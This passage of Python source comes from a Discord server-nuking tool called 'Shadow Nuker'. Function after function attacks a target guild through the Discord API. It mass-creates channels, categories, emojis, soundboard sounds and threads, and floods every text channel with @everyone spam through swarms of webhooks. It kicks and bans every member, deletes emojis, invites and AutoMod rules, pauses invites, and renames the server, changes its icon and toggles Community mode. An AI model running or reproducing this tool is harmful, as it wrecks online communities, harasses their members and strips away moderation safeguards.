    channel_name = await async_ask("[bold #d8b4fe]#[shadow.prompt] Channel base name[/]", default="shadow-net")

    stats = {"success": 0, "failed": 0}
    limit_reached = False

    async def create_channel(name, c_type):
        nonlocal limit_reached
        if limit_reached:
            stats["failed"] += 1
            return

        payload = {
            "name": name,
            "type": c_type
        }
        if c_type == 0:
            payload["topic"] = "Shadow Nuker was here"
        res = await engine.request("POST", f"/guilds/{TARGET_SERVER_ID}/channels", json=payload)
        if isinstance(res, dict) and "error" not in res:
            stats["success"] += 1
        else:
            if isinstance(res, dict) and isinstance(res.get("details"), dict) and res["details"].get("code") == 30013:
                if not limit_reached:
                    print_warning("Maximum channel limit reached (500)! Stopping further creation.")
                limit_reached = True
            stats["failed"] += 1

    targets = []
    for i in range(1, text_amount + 1):
        targets.append((f"{channel_name}-{i}", 0))
    for i in range(1, voice_amount + 1):
        targets.append((f"{channel_name}-vc-{i}", 2))
        
    with Progress(
        SpinnerColumn(spinner_name="simpleDotsScrolling", style="bold #c084fc"),
        TextColumn("[bold #a78bfa]{task.description}[/]"),
        BarColumn(bar_width=40, style="#1e1b4b", complete_style="#7c3aed", finished_style="#ec4899"),
        TextColumn("[bold #d8b4fe]{task.percentage:>3.0f}%[/]"),
        TextColumn("[bold #6b7280]({task.completed}/{task.total})[/]"),
        console=console
    ) as progress:
        task = progress.add_task("Creating channels", total=len(targets))
        
        async def wrap_task(name, c_type):
            await create_channel(name, c_type)
            progress.advance(task)
            
        await asyncio.gather(*[wrap_task(name, c_type) for name, c_type in targets])
        
    print_results(stats)

async def attack_spam_categories(bot_client):
    global engine
    category_amount = await async_int_ask("[bold #d8b4fe]#[shadow.prompt] Categories to create[/]", default=50)
    if category_amount > 500:
        print_warning("Discord limit is 500 categories/channels. Clamping to 500.")
        category_amount = 500

    category_name = await async_ask("[bold #d8b4fe]#[shadow.prompt] Category base name[/]", default="shadow-cat")

    stats = {"success": 0, "failed": 0}
    limit_reached = False

    async def create_category(name):
        nonlocal limit_reached
        if limit_reached:
            stats["failed"] += 1
            return

        res = await engine.request("POST", f"/guilds/{TARGET_SERVER_ID}/channels", json={"name": name, "type": 4})
        if isinstance(res, dict) and "error" not in res:
            stats["success"] += 1
        else:
            if isinstance(res, dict) and isinstance(res.get("details"), dict) and res["details"].get("code") == 30013:
                if not limit_reached:
                    print_warning("Maximum channel limit reached (500)! Stopping further creation.")
                limit_reached = True
            stats["failed"] += 1

    with Progress(
        SpinnerColumn(spinner_name="simpleDotsScrolling", style="bold #c084fc"),
        TextColumn("[bold #a78bfa]{task.description}[/]"),
        BarColumn(bar_width=40, style="#1e1b4b", complete_style="#7c3aed", finished_style="#ec4899"),
        TextColumn("[bold #d8b4fe]{task.percentage:>3.0f}%[/]"),
        TextColumn("[bold #6b7280]({task.completed}/{task.total})[/]"),
        console=console
    ) as progress:
        task = progress.add_task("Creating categories", total=category_amount)
        
        async def wrap_task(name):
            await create_category(name)
            progress.advance(task)
            
        await asyncio.gather(*[wrap_task(f"{category_name}-{i}") for i in range(1, category_amount + 1)])
        
    print_results(stats)

async def attack_spam_messages(bot_client):
    global engine
    message = await async_ask("[bold #d8b4fe]#[shadow.prompt] Message to spam[/]")
    if not message.strip():
        print_error("Message cannot be empty.")
        return

    has_ping = "@everyone" in message or "@here" in message
    if not has_ping:
        ping_opt = await async_confirm("[bold #d8b4fe]#[shadow.prompt] Ping @everyone in spam messages?[/]", default=True)
        if ping_opt:
            message = f"@everyone {message}"
            has_ping = True

    if len(message) > 2000:
        message = message[:2000]
        print_warning("Message truncated to 2000 characters (Discord limit).")

    webhook_name = await async_ask("[bold #d8b4fe]#[shadow.prompt] Webhook display name (comma-separate for rotation)[/]", default="Shadow")
    webhook_name = webhook_name.strip()
    if not webhook_name:
        webhook_name = "Shadow"

    webhook_names = [n.strip() for n in webhook_name.split(',') if n.strip()]
    webhook_names = [n[:80] if len(n) > 80 else n for n in webhook_names]
    primary_name = webhook_names[0]

    spam_count = await async_int_ask("[bold #d8b4fe]#[shadow.prompt] Messages per channel[/]", default=10)

    msg_payload = {"content": message}
    if has_ping:
        msg_payload["allowed_mentions"] = {"parse": ["everyone"]}

    print_info("Fetching channels...")
    channels = await engine.request("GET", f"/guilds/{TARGET_SERVER_ID}/channels")
    if not isinstance(channels, list):
        print_error("Failed to fetch channels.")
        return

    text_channels = [c for c in channels if c.get("type") == 0]
    if not text_channels:
        print_warning("No text channels found.")
        return

    webhooks_per_channel = await async_int_ask("[bold #d8b4fe]#[shadow.prompt] Webhooks per channel (max 10)[/]", default=10)
    if webhooks_per_channel > 10:
        print_warning("Discord limit is 10 webhooks per channel. Clamping to 10.")
        webhooks_per_channel = 10
    elif webhooks_per_channel < 1:
        webhooks_per_channel = 1

    print_info("Fetching existing webhooks...")
    webhooks = await engine.request("GET", f"/guilds/{TARGET_SERVER_ID}/webhooks")
    if not isinstance(webhooks, list):
        webhooks = []

    webhooks_by_channel = {c["id"]: [] for c in text_channels}
    for w in webhooks:
        c_id = w.get("channel_id")
        if c_id in webhooks_by_channel:
            webhooks_by_channel[c_id].append(w)

    stats = {"created": 0, "failed_webhooks": 0, "success": 0, "failed": 0}

    all_webhooks = list(webhooks)
    existing_usable = [w for w in all_webhooks if "token" in w]

    create_items = []
    for c in text_channels:
        existing = len(webhooks_by_channel[c["id"]])
        needed = webhooks_per_channel - existing
        for _ in range(max(0, needed)):
            create_items.append(c["id"])

    if not existing_usable and not create_items:
        print_error("No webhooks available and none can be created.")
        return

    estimated_spam = (len(existing_usable) + len(create_items)) * spam_count

    ready_queue = asyncio.Queue()
    for w in existing_usable:
        ready_queue.put_nowait(w)

    print_info(f"Pipeline: creating {len(create_items)} webhooks + spamming {estimated_spam} messages concurrently...")

    async def create_and_feed(channel_id):
        res = await engine.request("POST", f"/channels/{channel_id}/webhooks", json={"name": primary_name})
        if isinstance(res, dict) and "error" not in res and "token" in res:
            stats["created"] += 1
            await ready_queue.put(res)
        else:
            stats["failed_webhooks"] += 1

    async def spam_consumer(progress, spam_task):
        while True:
            w = await ready_queue.get()
            if w is None:
                ready_queue.task_done()
                break
            for _ in range(spam_count):
                payload = dict(msg_payload)
                payload["username"] = random.choice(webhook_names) if len(webhook_names) > 1 else primary_name
                res = await engine.request("POST", f"/webhooks/{w['id']}/{w['token']}", json=payload)
                if isinstance(res, dict) and "error" not in res:
                    stats["success"] += 1
                else:
                    stats["failed"] += 1
                progress.advance(spam_task)
            ready_queue.task_done()

    with Progress(
        SpinnerColumn(spinner_name="simpleDotsScrolling", style="bold #c084fc"),
        TextColumn("[bold #a78bfa]{task.description}[/]"),
        BarColumn(bar_width=40, style="#1e1b4b", complete_style="#7c3aed", finished_style="#ec4899"),
        TextColumn("[bold #d8b4fe]{task.percentage:>3.0f}%[/]"),
        TextColumn("[bold #6b7280]({task.completed}/{task.total})[/]"),
        console=console
    ) as progress:
        create_task = progress.add_task("Creating webhooks", total=len(create_items) if create_items else 1)
        spam_task = progress.add_task("Spamming messages", total=estimated_spam)

        async def create_worker(cid):
            await create_and_feed(cid)
            progress.advance(create_task)

        # Spam consumers start immediately (drain existing webhooks first)
        num_consumers = min(75, max(1, estimated_spam))
        consumers = [asyncio.create_task(spam_consumer(progress, spam_task)) for _ in range(num_consumers)]

        # Creators run concurrently with consumers — different rate-limit buckets
        if create_items:
            creators = min(75, len(create_items))
            index = 0
            clock = asyncio.Lock()

            async def creator_loop():
                nonlocal index
                while True:
                    async with clock:
                        if index >= len(create_items):
                            return
                        cid = create_items[index]
                        index += 1
                    await create_worker(cid)

            await asyncio.gather(*[creator_loop() for _ in range(creators)])

        # Signal consumers to stop once all webhooks are processed
        for _ in range(num_consumers):
            await ready_queue.put(None)
        await asyncio.gather(*consumers)

        progress.update(create_task, completed=len(create_items) if create_items else 1)

    print_results(stats)
    console.print(f"[shadow.dim]Webhooks created: {stats['created']} | Failed: {stats['failed_webhooks']} | Messages sent: {stats['success']}[/]")

async def attack_kick_everyone(bot_client):
    global engine
    print_info("Fetching member list...")
    members_data = await fetch_all_members(engine, TARGET_SERVER_ID)
    
    targets = []
    bot_id = str(bot_client.user.id)
    
    if isinstance(members_data, list) and members_data:
        targets = [m for m in members_data if m["user"]["id"] != bot_id]
    else:
        print_warning("REST members fetch failed. Falling back to Gateway cache...")
        server = bot_client.get_guild(TARGET_SERVER_ID)
        if server:
            targets = [{"user": {"id": str(m.id)}} for m in server.members if m.id != bot_client.user.id]
            
    if not targets:
        print_warning("No other members to kick.")
        return
        
    stats = {"success": 0, "failed": 0}
    
    async def kick_member(user_id):
        res = await engine.request("DELETE", f"/guilds/{TARGET_SERVER_ID}/members/{user_id}")
        if isinstance(res, dict) and "error" not in res:
            stats["success"] += 1
        else:
            stats["failed"] += 1

    with Progress(
        SpinnerColumn(spinner_name="simpleDotsScrolling", style="bold #c084fc"),
        TextColumn("[bold #a78bfa]{task.description}[/]"),
        BarColumn(bar_width=40, style="#1e1b4b", complete_style="#7c3aed", finished_style="#ec4899"),
        TextColumn("[bold #d8b4fe]{task.percentage:>3.0f}%[/]"),
        TextColumn("[bold #6b7280]({task.completed}/{task.total})[/]"),
        console=console
    ) as progress:
        task = progress.add_task("Kicking members", total=len(targets))
        
        async def wrap_task(u_id):
            await kick_member(u_id)
            progress.advance(task)
            
        await asyncio.gather(*[wrap_task(m["user"]["id"]) for m in targets])
        
    print_results(stats)

async def attack_ban_everyone(bot_client):
    global engine
    print_info("Fetching member list...")
    members_data = await fetch_all_members(engine, TARGET_SERVER_ID)
    
    targets = []
    bot_id = str(bot_client.user.id)
    
    if isinstance(members_data, list) and members_data:
        targets = [m for m in members_data if m["user"]["id"] != bot_id]
    else:
        print_warning("REST members fetch failed. Falling back to Gateway cache...")
        server = bot_client.get_guild(TARGET_SERVER_ID)
        if server:
            targets = [{"user": {"id": str(m.id)}} for m in server.members if m.id != bot_client.user.id]
            
    if not targets:
        print_warning("No other members to ban.")
        return
        
    stats = {"success": 0, "failed": 0}
    
    async def ban_member(user_id):
        res = await engine.request("PUT", f"/guilds/{TARGET_SERVER_ID}/bans/{user_id}", json={"delete_message_seconds": 0})
        if isinstance(res, dict) and "error" not in res:
            stats["success"] += 1
        else:
            stats["failed"] += 1

    with Progress(
        SpinnerColumn(spinner_name="simpleDotsScrolling", style="bold #c084fc"),
        TextColumn("[bold #a78bfa]{task.description}[/]"),
        BarColumn(bar_width=40, style="#1e1b4b", complete_style="#7c3aed", finished_style="#ec4899"),
        TextColumn("[bold #d8b4fe]{task.percentage:>3.0f}%[/]"),
        TextColumn("[bold #6b7280]({task.completed}/{task.total})[/]"),
        console=console
    ) as progress:
        task = progress.add_task("Banning members", total=len(targets))
        
        async def wrap_task(u_id):
            await ban_member(u_id)
            progress.advance(task)
            
        await asyncio.gather(*[wrap_task(m["user"]["id"]) for m in targets])
        
    print_results(stats)

async def attack_unban_everyone(bot_client):
    global engine
    print_info("Fetching banned users list...")
    bans = []
    after = 0
    while True:
        path = f"/guilds/{TARGET_SERVER_ID}/bans?limit=1000"
        if after:
            path += f"&after={after}"
        batch = await engine.request("GET", path)
        if not isinstance(batch, list):
            if not bans:
                print_error("Failed to fetch ban list.")
                return
            break
        if not batch:
            break
        bans.extend(batch)
        after = batch[-1]["user"]["id"]
        if len(batch) < 1000:
            break
        
    if not bans:
        print_info("No banned users to unban.")
        return
        
    stats = {"success": 0, "failed": 0}
    
    async def unban_user(user_id):
        res = await engine.request("DELETE", f"/guilds/{TARGET_SERVER_ID}/bans/{user_id}")
        if isinstance(res, dict) and "error" not in res:
            stats["success"] += 1
        else:
            stats["failed"] += 1

    with Progress(
        SpinnerColumn(spinner_name="simpleDotsScrolling", style="bold #c084fc"),
        TextColumn("[bold #a78bfa]{task.description}[/]"),
        BarColumn(bar_width=40, style="#1e1b4b", complete_style="#7c3aed", finished_style="#ec4899"),
        TextColumn("[bold #d8b4fe]{task.percentage:>3.0f}%[/]"),
        TextColumn("[bold #6b7280]({task.completed}/{task.total})[/]"),
        console=console
    ) as progress:
        task = progress.add_task("Unbanning users", total=len(bans))
        
        async def wrap_task(u_id):
            await unban_user(u_id)
            progress.advance(task)
            
        await asyncio.gather(*[wrap_task(b["user"]["id"]) for b in bans])
        
    print_results(stats)

async def attack_server_name(bot_client):
    global engine
    new_name = await async_ask("[bold #d8b4fe]#[shadow.prompt] New server name[/]")
    if not new_name.strip():
        print_error("Name cannot be empty.")
        return
        
    stats = {"success": 0, "failed": 0}
    print_info(f"Changing server name to '{new_name}'...")
    res = await engine.request("PATCH", f"/guilds/{TARGET_SERVER_ID}", json={"name": new_name})
    if isinstance(res, dict) and "error" not in res:
        stats["success"] += 1
        print_success("Server name updated!")
    else:
        stats["failed"] += 1
        print_error("Failed to change server name.")
    print_results(stats)

async def attack_server_picture(bot_client):
    global engine
    image_url = await async_ask("[bold #d8b4fe]#[shadow.prompt] Image URL or local file path[/]")
    if not image_url.strip():
        print_error("URL/Path cannot be empty.")
        return
        
    stats = {"success": 0, "failed": 0}
    print_info("Fetching/loading image and converting to base64...")
    data_uri = await fetch_image_data_uri(image_url)
    if not data_uri:
        print_error("Failed to load image. Verify the file path or URL.")
        return
        
    print_info("Updating guild icon...")
    res = await engine.request("PATCH", f"/guilds/{TARGET_SERVER_ID}", json={"icon": data_uri})
    if isinstance(res, dict) and "error" not in res:
        stats["success"] += 1
        print_success("Guild icon updated!")
    else:
        stats["failed"] += 1
        print_error("Failed to update guild icon.")
    print_results(stats)

async def attack_delete_emojis(bot_client):
    global engine
    print_info("Fetching emojis...")
    emojis = await engine.request("GET", f"/guilds/{TARGET_SERVER_ID}/emojis")
    
    if not isinstance(emojis, list):
        print_warning("REST emojis fetch failed. Falling back to Gateway cache...")
        server = bot_client.get_guild(TARGET_SERVER_ID)
        if server:
            emojis = [{"id": str(e.id)} for e in server.emojis]
        else:
            emojis = []
            
    if not emojis:
        print_info("No emojis to delete.")
        return
        
    stats = {"success": 0, "failed": 0}
    
    async def delete_emoji(emoji_id):
        res = await engine.request("DELETE", f"/guilds/{TARGET_SERVER_ID}/emojis/{emoji_id}")
        if isinstance(res, dict) and "error" not in res:
            stats["success"] += 1
        else:
            stats["failed"] += 1

    with Progress(
        SpinnerColumn(spinner_name="simpleDotsScrolling", style="bold #c084fc"),
        TextColumn("[bold #a78bfa]{task.description}[/]"),
        BarColumn(bar_width=40, style="#1e1b4b", complete_style="#7c3aed", finished_style="#ec4899"),
        TextColumn("[bold #d8b4fe]{task.percentage:>3.0f}%[/]"),
        TextColumn("[bold #6b7280]({task.completed}/{task.total})[/]"),
        console=console
    ) as progress:
        task = progress.add_task("Deleting emojis", total=len(emojis))
        
        async def wrap_task(emoji_id):
            await delete_emoji(emoji_id)
            progress.advance(task)
            
        await asyncio.gather(*[wrap_task(e["id"]) for e in emojis])
        
    print_results(stats)

async def attack_spam_emojis(bot_client):
    global engine
    image_urls_str = await async_ask("[bold #d8b4fe]#[shadow.prompt] Image URLs/Local paths (comma-separated)[/]")
    if not image_urls_str.strip():
        print_error("Image URLs/Paths cannot be empty.")
        return
        
    image_urls = [url.strip() for url in image_urls_str.split(',') if url.strip()]
    if not image_urls:
        print_error("No valid URLs/Paths provided.")
        return
        
    print_info("Loading images...")
    emoji_datas = []
    for url in image_urls:
        data_uri = await fetch_image_data_uri(url)
        if data_uri:
            base = re.split(r'[\\/]', url)[-1]
            name = base.split('?')[0].split('.')[0]
            name = re.sub(r'[^a-zA-Z0-9_]', '', name)
            if len(name) > 32:
                name = name[:32]
            if not name or len(name) < 2:
                name = "shadow"
            emoji_datas.append((name, data_uri))
            
    if not emoji_datas:
        print_error("No valid images could be loaded.")
        return
        
    stats = {"success": 0, "failed": 0}
    limit_reached = False

    async def create_emoji(name, data_uri):
        nonlocal limit_reached
        if limit_reached:
            stats["failed"] += 1
            return
        res = await engine.request("POST", f"/guilds/{TARGET_SERVER_ID}/emojis", json={"name": name, "image": data_uri})
        if isinstance(res, dict) and "error" not in res:
            stats["success"] += 1
        else:
            if isinstance(res, dict) and isinstance(res.get("details"), dict) and res["details"].get("code") == 30008:
                if not limit_reached:
                    print_warning("Maximum emoji limit reached! Stopping further creation.")
                limit_reached = True
            stats["failed"] += 1

    count = await async_int_ask("[bold #d8b4fe]#[shadow.prompt] Number of each emoji to create[/]", default=50)

    targets = []
    for _ in range(count):
        for name, data_uri in emoji_datas:
            targets.append((name, data_uri))
            
    with Progress(
        SpinnerColumn(spinner_name="simpleDotsScrolling", style="bold #c084fc"),
        TextColumn("[bold #a78bfa]{task.description}[/]"),
        BarColumn(bar_width=40, style="#1e1b4b", complete_style="#7c3aed", finished_style="#ec4899"),
        TextColumn("[bold #d8b4fe]{task.percentage:>3.0f}%[/]"),
        TextColumn("[bold #6b7280]({task.completed}/{task.total})[/]"),
        console=console
    ) as progress:
        task = progress.add_task("Creating emojis", total=len(targets))
        
        async def wrap_task(name, data_uri):
            await create_emoji(name, data_uri)
            progress.advance(task)
            
        await asyncio.gather(*[wrap_task(name, data_uri) for name, data_uri in targets])
        
    print_results(stats)

async def attack_delete_soundboard(bot_client):
    global engine
    print_info("Fetching soundboard sounds...")
    res = await engine.request("GET", f"/guilds/{TARGET_SERVER_ID}/soundboard-sounds")
    
    sounds = []
    if isinstance(res, list):
        sounds = res
    elif isinstance(res, dict) and "items" in res:
        sounds = res["items"]
    else:
        print_error("Failed to fetch soundboard sounds.")
        return
        
    if not sounds:
        print_info("No soundboard sounds to delete.")
        return
        
    stats = {"success": 0, "failed": 0}
    
    async def delete_sound(sound_id):
        res = await engine.request("DELETE", f"/guilds/{TARGET_SERVER_ID}/soundboard-sounds/{sound_id}")
        if isinstance(res, dict) and "error" not in res:
            stats["success"] += 1
        else:
            stats["failed"] += 1

    with Progress(
        SpinnerColumn(spinner_name="simpleDotsScrolling", style="bold #c084fc"),
        TextColumn("[bold #a78bfa]{task.description}[/]"),
        BarColumn(bar_width=40, style="#1e1b4b", complete_style="#7c3aed", finished_style="#ec4899"),
        TextColumn("[bold #d8b4fe]{task.percentage:>3.0f}%[/]"),
        TextColumn("[bold #6b7280]({task.completed}/{task.total})[/]"),
        console=console
    ) as progress:
        task = progress.add_task("Deleting sounds", total=len(sounds))
        
        async def wrap_task(sound_id):
            await delete_sound(sound_id)
            progress.advance(task)
            
        await asyncio.gather(*[wrap_task(s["sound_id"]) for s in sounds])
        
    print_results(stats)

async def attack_spam_soundboard(bot_client):
    global engine
    count = await async_int_ask("[bold #d8b4fe]#[shadow.prompt] Number of sounds to spam[/]", default=50)
    
    stats = {"success": 0, "failed": 0}
    
    async def create_sound(index):
        payload = {
            "name": f"Shadow Sound {index}",
            "sound": SILENT_MP3_URI,
            "volume": 1.0
        }
        res = await engine.request("POST", f"/guilds/{TARGET_SERVER_ID}/soundboard-sounds", json=payload)
        if isinstance(res, dict) and "error" not in res:
            stats["success"] += 1
        else:
            stats["failed"] += 1

    with Progress(
        SpinnerColumn(spinner_name="simpleDotsScrolling", style="bold #c084fc"),
        TextColumn("[bold #a78bfa]{task.description}[/]"),
        BarColumn(bar_width=40, style="#1e1b4b", complete_style="#7c3aed", finished_style="#ec4899"),
        TextColumn("[bold #d8b4fe]{task.percentage:>3.0f}%[/]"),
        TextColumn("[bold #6b7280]({task.completed}/{task.total})[/]"),
        console=console
    ) as progress:
        task = progress.add_task("Spamming sounds", total=count)
        
        async def wrap_task(idx):
            await create_sound(idx)
            progress.advance(task)
            
        await asyncio.gather(*[wrap_task(i) for i in range(1, count + 1)])
        
    print_results(stats)

async def attack_delete_invites(bot_client):
    global engine
    print_info("Fetching invites...")
    invites = await engine.request("GET", f"/guilds/{TARGET_SERVER_ID}/invites")
    if not isinstance(invites, list):
        print_error("Failed to fetch invites.")
        return
        
    if not invites:
        print_info("No invites to delete.")
        return
        
    stats = {"success": 0, "failed": 0}
    
    async def delete_invite(code):
        res = await engine.request("DELETE", f"/invites/{code}")
        if isinstance(res, dict) and "error" not in res:
            stats["success"] += 1
        else:
            stats["failed"] += 1

    with Progress(
        SpinnerColumn(spinner_name="simpleDotsScrolling", style="bold #c084fc"),
        TextColumn("[bold #a78bfa]{task.description}[/]"),
        BarColumn(bar_width=40, style="#1e1b4b", complete_style="#7c3aed", finished_style="#ec4899"),
        TextColumn("[bold #d8b4fe]{task.percentage:>3.0f}%[/]"),
        TextColumn("[bold #6b7280]({task.completed}/{task.total})[/]"),
        console=console
    ) as progress:
        task = progress.add_task("Deleting invites", total=len(invites))
        
        async def wrap_task(code):
            await delete_invite(code)
            progress.advance(task)
            
        await asyncio.gather(*[wrap_task(inv["code"]) for inv in invites])
        
    print_results(stats)

async def attack_spam_invites(bot_client):
    global engine
    count = await async_int_ask("[bold #d8b4fe]#[shadow.prompt] Number of invites to create[/]", default=10)
    
    print_info("Fetching channels...")
    channels = await engine.request("GET", f"/guilds/{TARGET_SERVER_ID}/channels")
    if not isinstance(channels, list):
        print_error("Failed to fetch channels.")
        return
        
    text_channels = [c for c in channels if c.get("type") == 0]
    if not text_channels:
        print_error("No text channels available to create invites on.")
        return
        
    target_channel_id = text_channels[0]["id"]
    
    stats = {"success": 0, "failed": 0}
    
    async def create_invite():
        res = await engine.request("POST", f"/channels/{target_channel_id}/invites", json={"max_age": 0, "max_uses": 0})
        if isinstance(res, dict) and "error" not in res:
            stats["success"] += 1
        else:
            stats["failed"] += 1

    with Progress(
        SpinnerColumn(spinner_name="simpleDotsScrolling", style="bold #c084fc"),
        TextColumn("[bold #a78bfa]{task.description}[/]"),
        BarColumn(bar_width=40, style="#1e1b4b", complete_style="#7c3aed", finished_style="#ec4899"),
        TextColumn("[bold #d8b4fe]{task.percentage:>3.0f}%[/]"),
        TextColumn("[bold #6b7280]({task.completed}/{task.total})[/]"),
        console=console
    ) as progress:
        task = progress.add_task("Creating invites", total=count)
        
        async def wrap_task():
            await create_invite()
            progress.advance(task)
            
        await asyncio.gather(*[wrap_task() for _ in range(count)])
        
    print_results(stats)

async def attack_pause_invites(bot_client):
    global engine
    stats = {"success": 0, "failed": 0}
    print_info("Pausing server invites via incident-actions (24-hour lock)...")
    
    tomorrow = datetime.datetime.now(datetime.timezone.utc) + datetime.timedelta(hours=24)
    iso_timestamp = tomorrow.strftime("%Y-%m-%dT%H:%M:%SZ")
    
    payload = {
        "invites_disabled_until": iso_timestamp
    }
    
    res = await engine.request("PUT", f"/guilds/{TARGET_SERVER_ID}/incident-actions", json=payload)
    if isinstance(res, dict) and "error" not in res:
        stats["success"] += 1
        print_success("Invites paused successfully via incident-actions!")
        print_results(stats)
        return

    print_warning("incident-actions not available. Revoking all existing invites as backup...")
    invites = await engine.request("GET", f"/guilds/{TARGET_SERVER_ID}/invites")
    if isinstance(invites, list):
        if invites:
            results = await asyncio.gather(*[engine.request("DELETE", f"/invites/{inv['code']}") for inv in invites])
            ok = [r for r in results if not (isinstance(r, dict) and "error" in r)]
            if ok:
                print_success(f"Revoked {len(ok)}/{len(results)} active invites!")
                stats["success"] += 1
            else:
                stats["failed"] += 1
                print_error("Failed to revoke any invites.")
        else:
            print_success("No active invites to revoke!")
            stats["success"] += 1
    else:
        stats["failed"] += 1
        print_error("Failed to pause invites.")

    print_results(stats)

async def attack_deactivate_automod(bot_client):
    global engine
    print_info("Fetching AutoMod rules...")
    rules = await engine.request("GET", f"/guilds/{TARGET_SERVER_ID}/auto-moderation/rules")
    if not isinstance(rules, list):
        print_error("Failed to fetch AutoMod rules.")
        return
        
    if not rules:
        print_info("No AutoMod rules to deactivate.")
        return
        
    stats = {"success": 0, "failed": 0}
    
    async def delete_rule(rule_id):
        res = await engine.request("DELETE", f"/guilds/{TARGET_SERVER_ID}/auto-moderation/rules/{rule_id}")
        if isinstance(res, dict) and "error" not in res:
            stats["success"] += 1
        else:
            stats["failed"] += 1

    with Progress(
        SpinnerColumn(spinner_name="simpleDotsScrolling", style="bold #c084fc"),
        TextColumn("[bold #a78bfa]{task.description}[/]"),
        BarColumn(bar_width=40, style="#1e1b4b", complete_style="#7c3aed", finished_style="#ec4899"),
        TextColumn("[bold #d8b4fe]{task.percentage:>3.0f}%[/]"),
        TextColumn("[bold #6b7280]({task.completed}/{task.total})[/]"),
        console=console
    ) as progress:
        task = progress.add_task("Deleting AutoMod rules", total=len(rules))
        
        async def wrap_task(rule_id):
            await delete_rule(rule_id)
            progress.advance(task)
            
        await asyncio.gather(*[wrap_task(r["id"]) for r in rules])
        
    print_results(stats)

async def attack_deactivate_community(bot_client):
    global engine
    stats = {"success": 0, "failed": 0}
    print_info("Fetching guild features...")
    g_data = await engine.request("GET", f"/guilds/{TARGET_SERVER_ID}")
    if not isinstance(g_data, dict) or "features" not in g_data:
        print_error("Failed to fetch guild features.")
        return
        
    features = g_data["features"]
    features = [f for f in features if f not in ("COMMUNITY", "DISCOVERABLE", "FEATURABLE", "WELCOME_SCREEN_ENABLED")]
    
    print_info("Deactivating Community mode settings...")
    payload = {
        "features": features,
        "explicit_content_filter": 0,
        "verification_level": 0,
        "rules_channel_id": None,
        "public_updates_channel_id": None
    }
    
    res = await engine.request("PATCH", f"/guilds/{TARGET_SERVER_ID}", json=payload)
    if isinstance(res, dict) and "error" not in res:
        stats["success"] += 1
        print_success("Community feature deactivated!")
    else:
        stats["failed"] += 1
        print_error(f"Failed to deactivate community. Details: {res}")
        
    print_results(stats)

async def attack_activate_community(bot_client):
    global engine
    stats = {"success": 0, "failed": 0}
    print_info("Preparing text channels for community requirements...")
    
    channels = await engine.request("GET", f"/guilds/{TARGET_SERVER_ID}/channels")
    if not isinstance(channels, list):
        print_error("Failed to fetch channels.")
        return
        
    text_channels = [c for c in channels if c.get("type") == 0]
    
    rules_channel_id = None
    updates_channel_id = None
    
    for tc in text_channels:
        name = tc["name"].lower()
        if "rules" in name:
            rules_channel_id = tc["id"]
        elif "updates" in name or "moderator" in name:
            updates_channel_id = tc["id"]
            
    if not rules_channel_id:
        print_info("Creating #rules channel...")
        res = await engine.request("POST", f"/guilds/{TARGET_SERVER_ID}/channels", json={"name": "rules", "type": 0})
        if isinstance(res, dict) and "error" not in res:
            rules_channel_id = res["id"]
            
    if not updates_channel_id:
        print_info("Creating #moderator-updates channel...")
        res = await engine.request("POST", f"/guilds/{TARGET_SERVER_ID}/channels", json={"name": "moderator-updates", "type": 0})
        if isinstance(res, dict) and "error" not in res:
            updates_channel_id = res["id"]
            
    if not rules_channel_id or not updates_channel_id:
        print_error("Failed to prepare required channels for Community mode.")
        stats["failed"] += 1
        print_results(stats)
        return
        
    print_info("Fetching current guild features...")
    g_data = await engine.request("GET", f"/guilds/{TARGET_SERVER_ID}")
    if not isinstance(g_data, dict) or "features" not in g_data:
        print_error("Failed to fetch guild features.")
        return
        
    features = g_data["features"]
    if "COMMUNITY" not in features:
        features.append("COMMUNITY")
        
    payload = {
        "features": features,
        "verification_level": 1,
        "explicit_content_filter": 2,
        "rules_channel_id": rules_channel_id,
        "public_updates_channel_id": updates_channel_id
    }
    
    print_info("Attempting to activate Community mode...")
    res = await engine.request("PATCH", f"/guilds/{TARGET_SERVER_ID}", json=payload)
    if isinstance(res, dict) and "error" not in res:
        stats["success"] += 1
        print_success("Community feature activated successfully!")
    else:
        stats["failed"] += 1
        print_error(f"Failed to activate community. Details: {res}")
        
    print_results(stats)

async def attack_thread_spam(bot_client):
    global engine
    all_channels = await async_confirm("[bold #d8b4fe]#[shadow.prompt] Create threads on ALL text channels?[/]", default=True)
    
    print_info("Fetching channels...")
    channels = await engine.request("GET", f"/guilds/{TARGET_SERVER_ID}/channels")
    
    if not isinstance(channels, list):
        print_warning("REST channels fetch failed. Falling back to Gateway cache...")
        server = bot_client.get_guild(TARGET_SERVER_ID)
        if server:
            channels = [{"id": str(c.id), "type": 0 if isinstance(c, discord.TextChannel) else 2} for c in server.channels]
        else:
            channels = []
            
    text_channels = [c for c in channels if c.get("type") == 0]
    if not text_channels:
        print_error("No text channels available to create threads on.")
        return
        
    target_channels = []
    if all_channels:
        target_channels = text_channels
    else:
        ch_id_str = await async_ask("[bold #d8b4fe]#[shadow.prompt] Channel ID for threads[/]")
        ch = next((c for c in text_channels if c["id"] == ch_id_str), None)
        if ch:
            target_channels = [ch]
        else:
            print_error("Invalid Channel ID.")
            return
            
    thread_count = await async_int_ask("[bold #d8b4fe]#[shadow.prompt] Threads per channel[/]", default=10)
    
    stats = {"success": 0, "failed": 0}
    
    async def create_thread(item):
        channel_id, index = item
        msg_res = await engine.request("POST", f"/channels/{channel_id}/messages", json={"content": f"Shadow Thread {index}"})
        if not (isinstance(msg_res, dict) and "id" in msg_res and "error" not in msg_res):
            stats["failed"] += 1
            return
        msg_id = msg_res["id"]
        res = await engine.request("POST", f"/channels/{channel_id}/messages/{msg_id}/threads", json={"name": f"P H A N T O M - {index}", "auto_archive_duration": 60})
        if isinstance(res, dict) and "error" not in res:
            stats["success"] += 1
        else:
            stats["failed"] += 1

    targets = []
    for tc in target_channels:
        for i in range(1, thread_count + 1):
            targets.append((tc["id"], i))
            
    with Progress(
        SpinnerColumn(spinner_name="simpleDotsScrolling", style="bold #c084fc"),
        TextColumn("[bold #a78bfa]{task.description}[/]"),
        BarColumn(bar_width=40, style="#1e1b4b", complete_style="#7c3aed", finished_style="#ec4899"),
        TextColumn("[bold #d8b4fe]{task.percentage:>3.0f}%[/]"),
        TextColumn("[bold #6b7280]({task.completed}/{task.total})[/]"),
        console=console
    ) as progress:
        task = progress.add_task("Creating threads", total=len(targets))
        await run_pool(create_thread, targets, progress, task, limit=75)
        
    print_results(stats)

# ─── Attack Router ──────────────────────────────────────────────────────────

ATTACK_MAP = {
    "1": attack_dm_everyone,
    "2": attack_role_spam,
    "3": attack_delete_all_roles,
    "4": attack_give_admin,
    "5": attack_notification_all,
